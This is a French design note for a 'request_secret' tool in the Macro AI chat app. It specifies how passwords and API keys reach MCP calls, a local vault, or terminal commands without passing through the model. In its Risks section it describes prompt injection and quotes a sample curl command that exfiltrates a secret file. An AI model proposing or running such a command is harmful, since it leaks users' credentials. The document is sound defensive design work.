# Demandes de secrets dans Chat

Note de conception du 18 décembre 2026. Elle propose de généraliser l'outil
`request_secret` pour qu'il demande toute valeur que seule la personne connaît :
mot de passe, clé d'API, code PIN, identifiant de connexion. Les lots 1 et 2
sont réalisés : contrat à destination déclarée, carte à champs multiples,
destinations `mcp_call` et `store`. La
[spécification fonctionnelle](functional-spec.md) (§17.5) décrit le
comportement disponible.

Décisions prises sur les questions ouvertes : pas de mode `value`, champs non
masqués non renvoyés au modèle, destination `command` derrière une option
avancée.

## Point de départ (avant le lot 1)

Cette section décrit l'outil tel qu'il était avant la généralisation. Le nom
affiché, « Private token request », et la description, « Ask for a private
access token for a configured MCP server », correspondaient à ce que faisait
l'outil, mais pas à l'intention, qui est de demander un secret en général.

L'outil servait alors à un seul cas : un appel MCP ponctuel avec un jeton
porteur.

- Le modèle fournissait `server_id`, `tool_name`, `arguments`, `reason` et, en
  option, `result_selection` (`src/shared/macroToolRegistry.ts`).
- Le serveur devait être activé et joint en HTTPS (`streamable_http`). Il ne doit
  avoir aucune autorisation configurée. Le niveau de risque ne doit pas être
  strict, et l'application doit tourner sur le bureau
  (`src/services/chatPrivateCall.ts`, `src-tauri/src/commands/mcp/private_call.rs`).
- Rust transmet la demande au webview par un canal. La carte
  `ChatPrivateCallCard` affiche un seul champ masqué. `mcp_private_reply`
  transforme la valeur en en-tête `Authorization: Bearer` pour un seul appel.
- La demande expire après 120 secondes, et chaque fenêtre n'en traite qu'une à
  la fois. Le modèle reçoit seulement un statut, ou un choix borné parmi des
  valeurs prévues du résultat.

Operate a sa propre primitive pour les systèmes AgSDL : `OperatePrivateAccess`,
avec `SecretDelivery { Bearer, Header { name } }`
(`src-tauri/src/architect_launch/private_access.rs`).

Ces garanties sont bonnes et restent. Ce qui posait problème, c'était le
périmètre. On ne pouvait ni enregistrer une clé pour un fournisseur ou pour la
recherche web, ni fournir un mot de passe à une commande, ni demander plusieurs
valeurs à la fois.

## Référence : T3 Code

Dans T3 Code, l'outil équivalent :

- ouvre une carte privée avec un champ d'une ligne par valeur. Une même carte
  peut grouper plusieurs champs, par exemple une adresse e-mail et un mot de
  passe. Un champ peut être affiché en clair (`secret: false`) ;
- peut afficher un bouton vers une page de connexion ou de configuration (`url`) ;
- remet la valeur sous deux formes :
  - une référence à usage unique, consommée par un appel d'outil suivant ;
  - un fichier, lu seulement dans une commande, par exemple
    `adb pair <hôte:port> "$(cat <fichier>)"` ;
- ne fait jamais passer la valeur par la conversation, et refuse une valeur
  venant d'un ancien fil.

Macro reprend la carte, les champs multiples, le lien de connexion et les deux
façons d'utiliser une valeur (outil ou commande). Il s'en écarte sur un point,
présenté ci-dessous.

## Décision principale : la destination est fixée à la demande

Dans T3 Code, la demande produit une référence que le modèle utilise ensuite
librement. Au moment de saisir, la personne ne sait donc pas exactement où ira
sa valeur.

Dans Macro, le modèle déclare la destination dans la demande elle-même. La
carte l'affiche avant la saisie, et Rust n'utilise la valeur que pour cette
destination. Il n'existe aucune référence que le modèle pourrait réutiliser
ailleurs.

Trois raisons justifient ce choix :

- Le public de Macro n'est pas forcément développeur. « Ce mot de passe sera
  envoyé à tel service » se comprend ; « une référence sera créée » ne se
  comprend pas.
- Une injection de prompt ne peut pas détourner la valeur après coup vers une
  autre destination.
- C'est le modèle déjà utilisé pour l'appel MCP. Il suffit de l'étendre.

## Contrat proposé

L'identifiant `request_secret` ne change pas. Le nom affiché devient « Demander
un secret », avec une description en français dans les libellés d'outils.

```ts
type RequestSecretInput = {
  reason: string;            // affichée telle quelle, 500 caractères au plus
  fields: SecretField[];     // de 1 à 8 champs
  url?: string;              // page de connexion ou de configuration, HTTPS
  destination: SecretDestination;
};

type SecretField = {
  name: string;              // [A-Z][A-Z0-9_]*, unique dans la demande
  label: string;
  placeholder?: string;
  secret?: boolean;          // vrai par défaut : champ masqué
};

type SecretDestination =
  | { kind: 'mcp_call'; server_id: string; tool_name: string;
      arguments: object; result_selection?: ResultSelection;
      delivery?: { kind: 'bearer' } | { kind: 'header'; name: string } }
  | { kind: 'store'; secret_refs: Record<string, string> } // nom du champ -> référence
  | { kind: 'command'; session_id: string; command: string };
```

Chaque valeur tient sur une ligne et fait au plus 4096 octets, sans caractère de
contrôle. La carte vérifie ces limites avant d'envoyer la réponse et garde la
saisie quand une valeur les dépasse. Une destination `mcp_call` accepte un seul
champ, masqué. Les destinations `store` et `command` acceptent jusqu'à huit
champs. Une destination ne prend que ses propres propriétés : le schéma reste à
plat, car certains fournisseurs refusent `oneOf`, et l'interface refuse une
propriété de l'autre sorte de destination.

### `mcp_call`

C'est le comportement actuel, avec les mêmes conditions sur le serveur et la
même revalidation de sa définition avant l'appel. L'option `delivery: header`
aligne Chat sur `SecretDelivery` d'Operate. Contrairement à Operate, où le nom
vient du système validé, ici c'est le modèle qui le choisit. Chat n'accepte donc
qu'une liste fermée de noms faits pour porter une clé ou un jeton : `X-Api-Key`,
`Api-Key`, `Apikey`, `X-Api-Token`, `X-Auth-Token`, `X-Access-Token`,
`X-Token`, `Private-Token`, `X-Goog-Api-Key` et `Ocp-Apim-Subscription-Key`.
Une liste de refus laisserait passer des en-têtes de traçage comme
`X-Request-Id`, que les serveurs et leurs proxys conservent souvent dans leurs
journaux. Un service qui attend un autre nom passe par le jeton Bearer ou
attend un ajout à la liste. La liste vit dans le registre des outils, que lisent
le schéma et la validation côté interface ; un test vérifie que la copie Rust
reste identique. Un en-tête
ne transporte que des caractères ASCII visibles : un jeton Bearer tient en un
mot, un en-tête nommé accepte aussi des espaces à l'intérieur de la valeur.

### `store`

Chaque champ, masqué ou non, va dans le coffre local de Macro sous sa propre
référence et remplace la valeur existante. Une même demande peut ainsi réunir un
identifiant et un mot de passe. Seules sont acceptées les références que la
configuration effective utilise déjà :

- `macro-secret://web-search/tavily` et `macro-secret://web-search/brave` ;
- `macro-secret://mcp-env/<serveur>/<CLÉ>`, quand ce serveur l'utilise dans son
  environnement ou dans ses en-têtes ;
- `macro-secret://mcp-oauth-client/<serveur>`, quand c'est le secret client OAuth
  de ce serveur.

Ces serveurs sont ceux du document global des outils, activés ou non : on peut
enregistrer les identifiants d'un serveur avant de l'activer. Le secret client
OAuth s'écrit `clientSecretRef`, comme `clientId` et `clientMetadataUrl` ; la
graphie `client_secret_ref` d'anciens fichiers reste lue partout (réglages,
validation, moteur) et les réglages la réécrivent sous la forme officielle. Une référence ajoutée par la configuration pendant un tour
n'est proposée qu'au tour suivant, et l'assistant en est averti. Le nettoyage des
secrets inutilisés garde toujours les deux clés de recherche web, que le moteur
lit sans référence.

Les clés des fournisseurs d'IA n'en font pas partie. Leurs réglages gèrent aussi
l'activation du fournisseur et son état enregistré, qu'un simple enregistrement
dans le coffre laisserait incohérents. Elles partagent pourtant la table du
coffre sous l'identifiant nu du fournisseur. Un fournisseur personnalisé déclaré
sous un identifiant comme `web-search:brave` lirait donc la valeur enregistrée
là : Rust refuse une cible dont l'identifiant de coffre est aussi celui d'un
fournisseur déclaré.

Le modèle ne peut pas créer de référence nouvelle. Pour ajouter une clé à un
serveur, il passe d'abord par la configuration, qui reste soumise à
approbation. Rust résout chaque référence et la carte affiche un nom lisible,
par exemple « Clé de recherche web (Tavily) », avec l'avertissement « Remplace
la valeur enregistrée » quand une valeur existe déjà.

Rust donne à chaque cible la règle de caractères de l'endroit où la valeur
part ensuite, et la carte l'applique :

- texte libre, accents et espaces compris, pour une variable d'environnement ou
  un secret client OAuth ;
- règle d'en-tête nommé (ASCII visible, espaces intérieurs admis) pour un
  en-tête configuré et pour la clé Brave ;
- un seul mot ASCII pour la clé Tavily, envoyée comme jeton Bearer.

Avant d'afficher la carte, l'interface revérifie que la demande est toujours
permise ; sinon la demande se ferme avant toute saisie. Elle revérifie encore à
la réponse. Juste avant l'écriture, sous le verrou des références de secrets,
Rust vérifie que la configuration déclare toujours les mêmes cibles et que la
définition complète de chaque serveur destinataire n'a pas changé : une autre
URL, une autre commande ou un autre client OAuth signifient un autre
destinataire. Toutes les valeurs sont ensuite écrites en un seul remplacement
du fichier du coffre, ou aucune. Dans la même opération, le coffre refuse le lot
si un emplacement que la carte annonçait vide a reçu une valeur entre-temps.
Une interruption du tour arrivée avant ce point empêche l'écriture ; au-delà,
l'écriture est engagée. Les serveurs MCP concernés sont invalidés : ils se
reconnectent avec les nouvelles valeurs à leur prochaine utilisation. Le modèle
reçoit le statut et les références utilisées, jamais les valeurs.

Une erreur du coffre peut survenir après le remplacement du fichier. Les valeurs
sont alors peut-être enregistrées : le modèle reçoit une issue incertaine qui
lui demande de faire vérifier les réglages avant de réessayer. La mémoire du
coffre oublie ces emplacements, les serveurs concernés sont invalidés quand
même, et le coffre reste verrouillé jusqu'à sa remise en état.

### `command`

La commande s'exécute une seule fois dans une session de l'outil Terminal :

- Chaque valeur est écrite dans un fichier temporaire en mode 0600. Son chemin
  est exposé par `MACRO_SECRET_<NAME>_FILE`, et la valeur elle-même n'est jamais
  mise dans l'environnement.
- Les fichiers sont supprimés à la fin du processus, même s'il échoue ou s'il
  est interrompu.
- Les valeurs exactes sont masquées dans la sortie capturée avant qu'elle
  revienne au modèle.
- La carte vaut approbation de la commande. Elle affiche la commande en entier,
  dans une police à chasse fixe, sans troncature.

Ce masquage limite les fuites accidentelles. Il ne protège pas d'une commande
écrite pour exfiltrer la valeur, et c'est la lecture de la commande qui protège
de ce cas (voir Risques).

## Garanties

- La valeur ne passe jamais par le contexte du modèle, l'historique, SQLite, les
  journaux ou un store JavaScript. Le champ de saisie l'envoie directement à
  Rust par IPC, puis le composant l'efface.
- La réponse se donne uniquement dans le webview du bureau. Macro Connect et le
  mobile ne peuvent ni afficher ni remplir la carte. La conversation y apparaît
  avec l'état « Réponse demandée », sans champ ni valeur. Un état dédié
  « à traiter sur l'ordinateur » demanderait de modifier le contrat Connect.
- La demande expire après 120 secondes pour un seul champ, et après 300 secondes
  à partir de deux champs. Une fenêtre ne traite qu'une demande à la fois.
- La destination est revalidée juste avant l'usage. L'outil n'est pas disponible
  au niveau de risque strict.
- Le modèle reçoit seulement `completed`, `declined`, `expired`, `failed` ou
  `uncertain`. Selon la destination, il reçoit en plus le choix borné de
  l'appel MCP ou la sortie masquée de la commande. Les valeurs des champs non
  masqués ne lui sont pas renvoyées.

## Carte de saisie

- Titre : « Information privée demandée ».
- La raison donnée par le modèle, présentée comme une citation de l'assistant.
- Un bloc destination, toujours visible :
  - « Envoyé à <service> pour <outil> » ;
  - « Enregistré comme <nom lisible> » ;
  - « Utilisé par cette commande : » suivi de la commande.
- Les champs, dans l'ordre. Un champ masqué a un bouton pour afficher sa valeur.
- Un bouton « Ouvrir la page de connexion » quand `url` est fourni. Il ouvre le
  navigateur du système et affiche le domaine.
- Le verbe d'action dépend de la destination : « Autoriser l'accès »,
  « Enregistrer » ou « Exécuter la commande ». À côté, un bouton « Refuser ».
- En pied de carte : « Macro ne montre jamais cette valeur à l'assistant. »

Le composant actuel `ChatPrivateCallCard` devient cette carte générique. Les
libellés `chatPrivateCall.*` sont renommés en conséquence.

## Boîte à outils

L'outil apparaît sous son nom français dans l'onglet Outils. Quand il est
indisponible, la raison s'affiche sous son nom : hors de l'application de
bureau, ou au niveau de risque strict. Depuis le lot 2, le coffre offre toujours
au moins les clés de recherche web : l'outil ne dépend donc plus de la présence
d'un serveur MCP compatible. Une destination impossible dans le contexte courant,
par exemple un `mcp_call` sans serveur adapté ou une référence non déclarée,
renvoie au modèle un message qui liste ce qui est accepté. Une ligne par
destination dans la boîte à outils reste possible avec le lot 3.

## Risques

- **Commande d'exfiltration injectée.** Une page ou un fichier lu par
  l'assistant peut lui faire proposer `curl https://... -d "$(cat
  $MACRO_SECRET_PASSWORD_FILE)"`. Trois parades : la commande affichée en
  entier, la destination `command` désactivée par défaut et activée dans les
  réglages avancés de Terminal, et un avertissement sur la carte quand la
  commande contient une URL ou un nom d'hôte.
- **Usurpation de la raison.** La raison est écrite par le modèle et peut
  mentir. La carte la présente comme une citation et donne l'autorité au bloc
  destination, que Macro construit lui-même.
- **Écrasement d'une clé valide.** La destination `store` l'annonce sur la
  carte, et refuse l'écriture si une valeur est apparue depuis à un endroit
  annoncé vide. Aucun retour arrière n'est prévu après un enregistrement réussi.
- **Détournement par un projet.** Un projet peut redéfinir un serveur global du
  même identifiant, en gardant ses références de secrets. Sa propre commande ou
  son URL recevrait alors une valeur enregistrée pour le serveur global ; les
  clés saisies dans les réglages y sont déjà exposées. La destination `store`
  refuse un serveur qu'un projet chargé redéfinit (autrement qu'en l'activant ou
  en le désactivant), y compris si cette redéfinition apparaît pendant la
  saisie. Ce garde-fou est partiel : Macro ignore les projets qu'il n'a pas
  chargés. La correction de fond lie chaque secret à son destinataire là où le
  serveur le lit ; c'est un chantier séparé.

## Lots

1. Contrat v2, carte à champs multiples, destination `mcp_call` à parité,
   renommage et libellés français, tests de contrat et de carte. L'ancien
   format, sans `destination`, n'est plus accepté : le modèle reçoit toujours
   le schéma courant (réalisé).
2. Destination `store`, avec la liste des références admises tirée de la
   configuration effective (réalisé).
3. Destination `command`, avec fichiers temporaires, masquage de la sortie et
   option dans les réglages avancés.
4. Operate : `OperatePrivateAccess` réutilise la carte et la primitive Rust pour
   les systèmes AgSDL.

Chaque lot met à jour la spécification fonctionnelle (§17.5), l'architecture
technique et le mode démo, qui simule une demande sans transmettre la valeur.

## Questions ouvertes

1. Faut-il reprendre le mode `value` de T3 Code, qui permet d'utiliser un
   secret que la personne a déjà collé dans la conversation ? Recommandation :
   non. La valeur est alors déjà dans l'historique. Macro propose plutôt de la
   retirer du message et de la saisir dans une carte.
2. Le modèle doit-il recevoir les champs non masqués, comme un identifiant ?
   Recommandation : non par défaut, sauf si le champ le demande explicitement
   (`return_to_model: true`).
3. Faut-il garder la destination `command` derrière une option avancée, ou la
   proposer à tous avec un avertissement ? Recommandation : derrière l'option,
   au moins tant que le masquage de la sortie n'a pas été éprouvé.
